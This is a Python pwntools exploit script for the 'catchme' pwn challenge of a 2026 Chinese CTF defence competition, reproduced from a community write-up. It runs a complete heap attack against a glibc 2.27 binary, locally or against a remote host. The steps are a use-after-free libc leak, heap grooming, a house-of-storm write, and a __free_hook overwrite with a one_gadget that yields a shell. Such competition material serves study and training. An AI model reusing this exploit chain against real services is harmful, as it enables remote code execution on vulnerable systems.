#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
catchme —— 第三届「长城杯」防护赛半决赛（2026-03-22）AWDP-Pwn

来源：先知社区 hellor《2026 CISCN&长城杯半决赛 AWDP-PWN》
      https://xz.aliyun.com/news/91900

原样保留作者 exp。用法：
    python exp.py              # 本地 ./catchme
    python exp.py remote       # 打远程（改下面 HOST/PORT）

前置：同目录放 catchme 与 libc.so.6（libc 2.27）

核心：
  1) UAF：free 后 show 泄 libc（main_arena+96 offset 0x3ebca0）
  2) edit 只能从 +8 写 => 常规 tcache poisoning 不可用，改走 house of storm 打 bk
  3) house of storm 要求堆地址 0x56 开头，程序 borrow 时吐 token(2) 供判断
  4) 覆写 __free_hook (0x3ed8e8) 为 one_gadget (0x4f302)
"""

import sys

from pwn import *

context(log_level="debug", os="linux", arch="amd64")

pr = lambda x: success('\x1b[01;38;5;214m' + hex(x) + '\x1b[0m')
sl = lambda x: p.sendline(x)
s = lambda x: p.send(x)
rt = lambda x: p.recvuntil(x)
ru = lambda x: u64(p.recv(x).ljust(8, b'\x00'))
ri = lambda x: int(p.recv(x), 16)
it = lambda: p.interactive()

FILE = './catchme'
HOST = 'TARGET'
PORT = 21733


def borrow(idx):
    rt(">>\n")
    sl('1')
    rt("(3)otter\n")
    sl(str(idx))


def delete(idx):
    rt(">>\n")
    sl("2")
    rt("index:\n")
    sl(str(idx))


def show(idx):
    rt(">>\n")
    sl("3")
    rt("index:\n")
    sl(str(idx))


def set_name(idx, content):
    rt(">>\n")
    sl("4")
    rt("index:\n")
    sl(str(idx))
    rt("set tag:\n")
    s(content)


def clean(idx):
    rt(">>\n")
    sl("6")
    rt("index:\n")
    sl(str(idx))


def pwn():
    while True:
        try:
            return _attempt()
        except EOFError:
            log.warning('EOF, 重试（多半是 token 不是 0x56）')


def _attempt():
    global p
    if len(sys.argv) > 1 and sys.argv[1] == 'remote':
        p = remote(HOST, PORT)
    else:
        p = process(FILE)

    # 堆风水
    for _ in range(7):
        borrow(3)
        delete(0)
        clean(0)

    borrow(1)   # 0
    borrow(1)   # 1
    delete(0)
    show(0)

    rt("tag:")
    leak = u64(p.recv(6).ljust(8, b'\x00'))
    log.info(f'leak: {hex(leak)}')

    libc_base = leak - 0x3ebca0
    log.info(f'libc: {hex(libc_base)}')

    borrow(2)   # 2

    rt("token(2):")
    tok = p.recvline().strip()
    val = int(tok, 16)
    print(tok)

    if val != 0x56:
        p.close()
        return False

    borrow(2)   # 3
    delete(2)

    free_hook = libc_base + 0x3ed8e8
    log.info(f'__free_hook: {hex(free_hook)}')

    set_name(2, p64(free_hook - 0x10 - 0x8))

    payload = p64(free_hook - 0x10 - 0x8 + 0x8)
    payload += p64(0)
    payload += p64(free_hook - 0x18 - 0x10 - 0x8 - 5)
    set_name(0, payload)

    one_gadget = libc_base + 0x4f302
    borrow(3)
    set_name(4, p64(one_gadget))
    delete(0)

    it()
    return True


if __name__ == '__main__':
    pwn()
